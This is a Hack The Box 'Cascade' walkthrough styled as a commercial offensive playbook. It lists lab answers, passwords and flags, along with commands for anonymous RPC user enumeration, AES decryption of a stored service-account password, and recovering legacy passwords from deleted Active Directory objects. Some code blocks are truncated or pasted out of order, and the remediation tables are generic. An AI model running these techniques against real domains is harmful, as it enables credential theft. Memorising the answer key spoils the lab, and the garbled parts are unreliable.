# ⚡ SecLabs Playbook: Cascade

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Windows-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Medium-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Cascade** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Cascade` |
| **Platform** | Hack The Box |
| **OS** | Windows |
| **Tier** | Medium |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** What is Ryan Thompson's username on Cascade?

* **Observed Evidence / Output:** r.thompson

![step_01.png](./images/step_01.png)

![step_02.png](./images/step_02.png)

```jsx
rpcclient -U "" -N 10.10.10.182 -c enumdomusers \
| awk -F'\\] ' '{print $2}' | awk '{print $1}' > users.txt
```

![step_03.png](./images/step_03.png)

```jsx
rpcclient -U "" -N 10.10.10.182 -c enumdomusers \
| awk -F'[][]' '/user:/{print $2}' > users.txt
```

> **Assessment Query / Target Milestone:** What is r.thompson's password?

* **Observed Evidence / Output:** rY4n5eva

![step_04.png](./images/step_04.png)

> **Assessment Query / Target Milestone:** What non-default share does r.thompson have access to?

* **Observed Evidence / Output:** Data

![step_05.png](./images/step_05.png)

![step_06.png](./images/step_06.png)

> **Assessment Query / Target Milestone:** What is the name of the temporary account that supposedly will be deleted at the end of 2018?

* **Observed Evidence / Output:** tempadmin

![step_07.png](./images/step_07.png)

> **Assessment Query / Target Milestone:** What is the s.smith user's password?

* **Observed Evidence / Output:** ```jsx
iconv -f UTF-16LE -t UTF-8 'VNC Install.reg' | less 
```

![step_08.png](./images/step_08.png)

![step_09.png](./images/step_09.png)

![step_10.png](./images/step_10.png)

![step_11.png](./images/step_11.png)

**Submit the flag located on the s.smith user's desktop.**

* **Observed Evidence / Output:** f878539a7f10329e5d648560db7768b9

![step_12.png](./images/step_12.png)

> **Assessment Query / Target Milestone:** What script is run whenever s.smith logs into Cascade?

* **Observed Evidence / Output:** MapAuditDrive.vbs

```jsx
net user s.smith /domain
```

![step_13.png](./images/step_13.png)

> **Assessment Query / Target Milestone:** What is the name of the sqlite database available in the share that s.smith can access?

* **Observed Evidence / Output:** audit.db

![step_14.png](./images/step_14.png)

> **Assessment Query / Target Milestone:** What is the name of the .NET executable that contains encrypted credentials for a user on the host?

* **Observed Evidence / Output:** CascAudit.exe

![step_15.png](./images/step_15.png)

> **Assessment Query / Target Milestone:** What is the password for arksvc?

* **Observed Evidence / Output:** w3lc0meFr31nd

![step_16.png](./images/step_16.png)

BQO5l5Kj9MdErXx6Q6AGOw==  w3lc0meFr31nd

```jsx
grep -Rni "DecryptString" decomp 
grep -RniE "AesKey|DefaultSettingValue|Settings" decomp
sqlite3 -header -column Audit.db "SELECT uname,pwd,domain FROM Ldap;"

python3 - <<'PY'
import sqlite3, base64
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad
```

```jsx
DB='Audit.db'
KEY=b'BQO5l5Kj9MdErXx6Q6AGOw=='          # <-- RELLENA con la que encontraste
IV =b'1tdyjCbY1Ix49842'          # del DLL
```

```jsx
con=sqlite3.connect(DB); cur=con.cursor()
for u,p,d in cur.execute("SELECT uname,pwd,domain FROM Ldap"):                                   <....
❯ python3 - <<'PY'
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad
import base64
key=b"c4scadek3y654321"
iv =b"1tdyjCbY1Ix49842"
ct =base64.b64decode("BQO5l5Kj9MdErXx6Q6AGOw==")
print(unpad(AES.new(key, AES.MODE_CBC, iv).decrypt(ct),16).decode())
PY
```

> **Assessment Query / Target Milestone:** What well-known Windows group is arksvc a member of?

* **Observed Evidence / Output:** AD Recycle Bin

![step_17.png](./images/step_17.png)

> **Assessment Query / Target Milestone:** What is the password for the administrator account?

* **Observed Evidence / Output:** baCT3r1aN00dles

![step_18.png](./images/step_18.png)

```jsx
ldapsearch -x -H ldap://10.10.10.182 \
-D 'arksvc@cascade.local' -w 'w3lc0meFr31nd' \
-b "CN=Deleted Objects,DC=cascade,DC=local" \
-E "1.2.840.113556.1.4.417" \
'(cascadeLegacyPwd=*)' sAMAccountName cascadeLegacyPwd -o ldif-wrap=no
```

![step_19.png](./images/step_19.png)

**Submit the flag located on the administrator user's desktop.**

* **Observed Evidence / Output:** 0a7f2d6732b18b8e84cc4bb91695143c

![step_20.png](./images/step_20.png)

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Apply zero-trust ingress filtering, patch exposed service to latest vendor release, and mandate MFA. | `powershell -Command "Test-NetConnection -ComputerName $TARGET_IP -Port $EXPOSED_PORT"` |
| **Local Privilege Escalation** | Implement LAPS for local administrator password rotation and audit token privileges. | `reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
